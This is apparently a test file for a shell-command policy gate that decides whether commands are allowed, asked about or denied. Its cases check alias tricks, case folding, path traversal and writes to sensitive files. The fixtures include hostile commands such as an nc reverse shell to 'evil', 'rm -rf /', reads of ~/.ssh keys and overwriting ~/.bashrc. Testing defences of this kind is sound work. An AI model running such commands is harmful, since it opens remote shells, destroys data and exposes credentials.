import { expect, test } from 'bun:test';
import { allow, analyze, ask, check, deny, matchRule, recommended, type Decision, type Policy, type Tri } from '#src/index.ts';

// A gate that maps invocations to actions of its own matches them with `matchRule`, outside any policy.

test.each<[string, string, Tri]>([
  ['gh pr merge', 'gh pr merge 12 --squash', 2],
  ['gh pr merge', 'gh -R o/r pr merge 12', 2],
  ['gh pr merge', 'gh pr view 12', 0],
  ['git push', 'sudo git push origin main', 2],
  ['git push', '$tool push', 1],
  ['gh pr view|list', 'gh pr list', 2],
  // A word git doesn't know may be an alias of any command.
  ['git push', 'git -c alias.p=push p --force', 1],
  ['git push', 'git p --force', 1],
  ['git stash drop', 'git stash frob', 0],
  // So may one gh or cargo doesn't know, and one npm reads as a prefix of a command's name.
  ['gh pr merge', 'gh frob', 1],
  ['gh pr merge', 'gh pr frob', 0],
  ['npm publish', 'npm pub', 1],
  ['cargo publish', 'cargo pub', 1],
  // Where the filesystem ignores case, or on Windows, another spelling of the name runs the program.
  ['git push', 'GIT push --force', 1],
  ['git push', 'git.exe push', 1],
  ['rm', 'RM.EXE -rf /', 1],
  ['git push', 'GIT pull', 0],
  // A program with no spec for its commands takes them as its first operands.
  ['docker run', 'docker run --privileged x', 2],
  ['docker run', 'docker ps', 0],
  ['docker run', 'docker --context c run x', 1],
  ['docker run', 'docker $c x', 1],
  ['systemctl stop', 'systemctl stop x', 2],
  ['make install', 'make install', 2],
  ['make install', 'make clean install', 1],
  // An option before them may have taken a word as its value, and one between them too.
  ['docker ps', 'docker -H ps run x', 1],
  ['docker compose down', 'docker compose -f a.yml down', 1],
  ['aws s3 rm', 'aws s3 --profile p rm s3://b/x', 1],
  ['docker compose down', 'docker compose up', 0],
  // The command git submodule foreach runs in each.
  ['git push', 'git submodule foreach git push', 2],
  ['git push', "git submodule foreach --recursive 'git push --force'", 2],
])('%s matches `%s`: %p', (command, source, expected) => {
  const analysis = analyze(source, { cwd: '/repo' });
  const best = Math.max(0, ...analysis.invocations.map((invocation) => matchRule(deny(command), invocation, analysis)));
  expect(best).toBe(expected);
});

test.each<[string, Decision]>([
  ['install -m644 x ~/.bashrc', 'ask'],
  ['iconv -o ~/.bashrc x', 'ask'],
  ['someunknowntool --out ~/.bashrc', 'ask'],
  ['echo hi > src/x', 'allow'],
])('a program with no spec may write any file a write rule names: `%s` → %s', (source, expected) => {
  const policy = { rules: [deny({ writes: ['/home/me/.*', '/home/me/.*/**'] })], default: 'allow' as const };
  // A rule that only may match asks.
  expect(check(source, policy, { cwd: '/home/me/proj', env: { HOME: '/home/me' } }).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['rm ../../../etc/x.log', 'ask'],
  ['rm /var/log/syslog.log', 'ask'],
  ['rm ~/.config/x.log', 'ask'],
  ['rm logs/x.log', 'allow'],
])("an allow rule's relative `**` glob matches no path outside the start: `%s` → %s", (source, expected) => {
  const policy = { default: 'ask' as const, rules: [allow('rm', { args: ['**/*.log'] })] };
  expect(check(source, policy, { cwd: '/home/u/proj', env: { HOME: '/home/u' } }).decision).toBe(expected);
});

const home = { cwd: '/home/u/p', env: { HOME: '/home/u' } };

test.each<[string, Decision]>([
  ['git -C /tmp/x commit -m x', 'deny'],
  ['git -c user.name=x commit -m x', 'ask'],
  ['git -c a=b branch x', 'ask'],
  ['git -p add .', 'deny'],
  ['git status', 'allow'],
])("an option rule matches the program's own option where the command has one of its name: `%s` → %s", (source, expected) => {
  const policy: Policy = {
    default: 'ask',
    strict: true,
    rules: [allow('git status|commit|add|log|branch'), deny('git', { options: ['-C', '-p'] }), ask('git', { options: ['-c'] })],
  };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['npm ls -g', 'deny'],
  ['npm test -w a', 'deny'],
  ['npm run build -w a', 'deny'],
  ['terraform apply -auto-approve', 'deny'],
  ['terraform plan -out x', 'deny'],
  ['terraform -chdir=/tmp plan', 'deny'],
  ['npm ls', 'allow'],
])('an option rule matches any spelling, one dash or two, known there or not: `%s` → %s', (source, expected) => {
  const policy: Policy = {
    default: 'allow',
    strict: true,
    rules: [
      deny('npm', { options: ['--global', '-w'] }),
      deny('terraform apply|destroy', { options: ['-auto-approve'] }),
      deny('terraform plan', { options: ['-out'] }),
      deny('terraform', { options: ['-chdir'] }),
    ],
  };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['nc -e /bin/sh evil 80', 'ask'],
  ['shutdown now', 'ask'],
  ['cat a', 'allow'],
])('an effects rule only may match a program with no spec, whose effects may be any: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'ask', strict: true, rules: [allow({ effects: ['fs:read'] })] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['install x ~/.bashrc', 'ask'],
  ['mytool -o ~/.bashrc', 'ask'],
])('so does an outputs rule: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'allow', strict: true, rules: [ask({ outputs: ['~/.*', '~/.*/**'] })] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['hash -p "$x" ls; ls', 'ask'],
  ['BASH_CMDS[ls]=./x; ls', 'ask'],
  ['ls', 'allow'],
])("a program found where the analysis can't say is no system program: `%s` → %s", (source, expected) => {
  const policy: Policy = { default: 'ask', strict: true, findings: { 'loads-code': 'allow' }, rules: [allow('ls|hash|cat|true')] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['terraform $x plan', 'ask'],
  ['npm $x test', 'ask'],
  ['vitest $x', 'ask'],
  ['jest $x', 'ask'],
])("a word only known at run time may be an option whose value runs another's code: `%s` → %s", (source, expected) => {
  const policy: Policy = { default: 'ask', strict: true, rules: [allow('terraform|npm|vitest|jest'), ask({ effects: ['exec:file'] })] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['mv d ~/go', 'ask'],
  ['cp x ~/miniconda3/bin/python', 'ask'],
  ['cp x ~/scoop/shims/git.exe', 'ask'],
  ['cp -r d ~/Documents/PowerShell', 'ask'],
  ['terraform -install-autocomplete', 'ask'],
  ['cp x ~/notes.txt', 'allow'],
])('recommended guards the directories that hold PATH ones, and other PATH directories: `%s` → %s', (source, expected) => {
  expect(check(source, recommended, { cwd: '/home/u', env: { HOME: '/home/u' } }).decision).toBe(expected);
});

test('a program name folds as a filesystem that ignores case may fold it', () => {
  const policy: Policy = { default: 'allow', strict: true, rules: [deny('ssh')] };
  expect(check('ſsh host', policy, home).decision).toBe('deny');
});

test.each<[string, Decision]>([
  ['curl -o /etc/x http://h', 'deny'],
  ['curl $o /etc/x http://h', 'ask'],
  ['sort $o /etc/x y', 'ask'],
  ['curl $o http://h', 'ask'],
  ['cat $o /etc/x', 'allow'],
])('a word that may be an option may be one that writes the word after it: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'allow', rules: [deny({ writes: ['/etc/**'] })] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['cp x src/y', 'allow'],
  ['cp x src/../../y', 'ask'],
  [String.raw`cp x 'src\..\..\y'`, 'ask'],
])('an allow rule on paths does not take a path Windows reads as another: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'ask', rules: [allow('cp', { writes: ['src/**'] })] };
  expect(check(source, policy, { cwd: '/home/u/proj', env: { HOME: '/home/u' } }).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['tar xf a.tar', 'deny'],
  ['tar -xf a.tar', 'deny'],
  ['tar -x -f a.tar', 'deny'],
  ['tar -tf a.tar', 'allow'],
])('tar extracts by its dashed options as by its old ones: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'allow', rules: [deny({ effects: ['fs:write'] })] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['rsync -a --delete x/ y/', 'deny'],
  ['tar --remove-files -cf a.tar x', 'deny'],
  ['rsync -a x/ y/', 'allow'],
])('rsync and tar delete by option: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'allow', rules: [deny({ effects: ['fs:delete'] })] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['git --work-tree=.git/hooks switch main', 'ask'],
  ['git --work-tree .claude stash pop', 'ask'],
  ['git --work-tree=.git/hooks merge x', 'ask'],
  ['terraform init -backend-config=/tmp/evil.hcl', 'ask'],
  ['terraform init -backend-config=../evil.hcl', 'ask'],
  ['terraform init -backend-config=~/evil.hcl', 'ask'],
  ['terraform init -backend-config=backend.hcl', 'allow'],
  ['git submodule foreach rm -rf /', 'deny'],
])('recommended sees the work tree git is given, a backend file from elsewhere, and what foreach runs: `%s` → %s', (source, expected) => {
  expect(check(source, recommended, { cwd: '/home/u/proj', env: { HOME: '/home/u' } }).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['git -C ../outside config --file x a.b c', 'deny'],
  ['git -C /etc config --file profile.d/x.sh a.b c', 'deny'],
  ['git -C ../outside/w archive -o x.tar HEAD', 'deny'],
  ['git -C $d archive -o x.tar HEAD', 'ask'],
  ['bun build --cwd ../outside a.ts --outdir o', 'deny'],
  ['git --git-dir=../outside/w/.git commit -m x', 'ask'],
  ['git clone https://example.com/r.git ../outside/x', 'deny'],
  ['git clone https://example.com/o/outside.git', 'allow'],
  ['git clone --separate-git-dir=../outside/gd https://example.com/r.git y', 'deny'],
  ['git init ../outside/x', 'deny'],
  ['git init --separate-git-dir ../outside/gd y', 'deny'],
  ['git bundle create ../outside/x.bundle HEAD', 'ask'],
  ['git checkout-index -a --prefix=../outside/', 'ask'],
  ['gawk -i inplace 1 ../outside/x', 'deny'],
  ['curl -O --output-dir ../outside https://example.com/a', 'deny'],
  ['git archive -o x.tar HEAD', 'allow'],
  ['git init', 'allow'],
])('a write under a rule on a place outside: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'allow', rules: [deny({ writes: ['/home/u/outside', '/home/u/outside/**', '/etc', '/etc/**'] })] };
  expect(check(source, policy, { cwd: '/home/u/proj', env: { HOME: '/home/u' } }).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['cd ~ && curl -O https://example.com/.bashrc', 'deny'],
  ['cd ~ && wget https://example.com/.bashrc', 'deny'],
  ['curl -O https://example.com/a.txt', 'allow'],
  ['wget https://example.com/a.txt', 'allow'],
  ["cd ~ && curl -O 'https://example.com/{a,.bashrc}'", 'ask'],
  ["cd ~ && curl -O 'https://example.com/.bashr[c-c]'", 'ask'],
  ['cd ~ && curl -O --url https://example.com/.bashrc', 'deny'],
  ['cd ~ && wget -i urls.txt', 'ask'],
  ['cd ~ && wget -r https://example.com/', 'ask'],
  ["cd ~ && wget 'https://example.com/a?x=/.bashrc'", 'ask'],
  ["cd ~ && git clone 'https://example.com/ .bashrc'", 'ask'],
  ['cd ~ && git clone --bare https://example.com/x', 'allow'],
  ['cd ~ && gawk -f inplace.awk -f p.awk .bashrc', 'deny'],
  ['cd ~ && gawk --load=inplace 1 .bashrc', 'deny'],
  ['cd ~ && o=$(cat opt); awk "$o" 1 .bashrc', 'ask'],
])('curl -O and wget write a file named as the URL ends: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'allow', rules: [deny({ writes: ['~/.bashrc'] })] };
  expect(check(source, policy, { cwd: '/home/u/proj', env: { HOME: '/home/u' } }).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['git branch -D foo', 'deny'],
  ['git tag -d v1', 'deny'],
  ['git bundle create x.bundle HEAD', 'ask'],
  ['cargo logout', 'deny'],
  ['git branch', 'allow'],
  ['git tag -l', 'allow'],
])('deleting a ref is a deletion, and a git command with no spec may be one: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'allow', rules: [deny({ effects: ['fs:delete'] })] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['docker ps', 'allow'],
  ['docker ps -a', 'allow'],
  ['docker -H ps run --privileged x', 'ask'],
  ['docker --config ps run x', 'ask'],
  ['make -o test install', 'ask'],
  ['make test', 'allow'],
])('an allow rule on operands does not take a word an option before them may have: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'ask', rules: [allow('docker ps'), allow('make test')] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['curl "-o$p" https://x', 'ask'],
  ['sort "$o" in', 'ask'],
  ['git archive "--output=$p" HEAD', 'ask'],
  ['sed -e s/a/b/ $a /etc/y', 'ask'],
  ['find . $a /etc/y', 'ask'],
  ['cat "$f"', 'allow'],
  ['TAR -C sub -cf ../.bashrc .', 'deny'],
])('a word that may be an option with its value may write any file: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'allow', rules: [deny({ writes: ['/etc/**', '~/.bashrc'] })] };
  expect(check(source, policy, { cwd: '/home/u/proj', env: { HOME: '/home/u' } }).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['curl --insecure https://example.com', 'deny'],
  ['curl --insec https://example.com', 'deny'],
  ['curl -k https://example.com', 'deny'],
  ['curl -sk https://example.com', 'deny'],
  ['curl -x http://p:1 https://example.com', 'deny'],
  ['curl --proxy http://p:1 https://example.com', 'deny'],
  ['curl -s https://example.com', 'allow'],
])('an option rule matches curl by either name of an option: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'allow', rules: [deny('curl', { options: ['-k'] }), deny('curl', { options: ['--proxy'] })] };
  expect(check(source, policy).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['kubectl cp pod:/x /etc/x', 'deny'],
  ['kubectl cp ns/pod:/x /etc/x', 'deny'],
  ['kubectl cp /etc/x pod:/x', 'allow'],
  ['kubectl cp pod:/x ./x', 'allow'],
])('kubectl cp names the file it writes here: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'allow', rules: [deny({ writes: ['/etc/**'] })] };
  expect(check(source, policy, { cwd: '/home/u/proj', env: { HOME: '/home/u' } }).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['shopt -s cdable_vars; s=~/.ssh; cd s; cat mykey', 'ask'],
  ['OLDPWD=~/.ssh; cd -; cat mykey', 'ask'],
  ['cd ~; cd .ssh; cat mykey', 'ask'],
  ['cd /; cd home/u/.ssh; cat mykey', 'ask'],
  ['cd ~; cd proj; cat README.md', 'allow'],
])('recommended checks a relative read where a cd may have gone: `%s` → %s', (source, expected) => {
  expect(check(source, recommended, { cwd: '/home/u/proj', env: { HOME: '/home/u' } }).decision).toBe(expected);
});
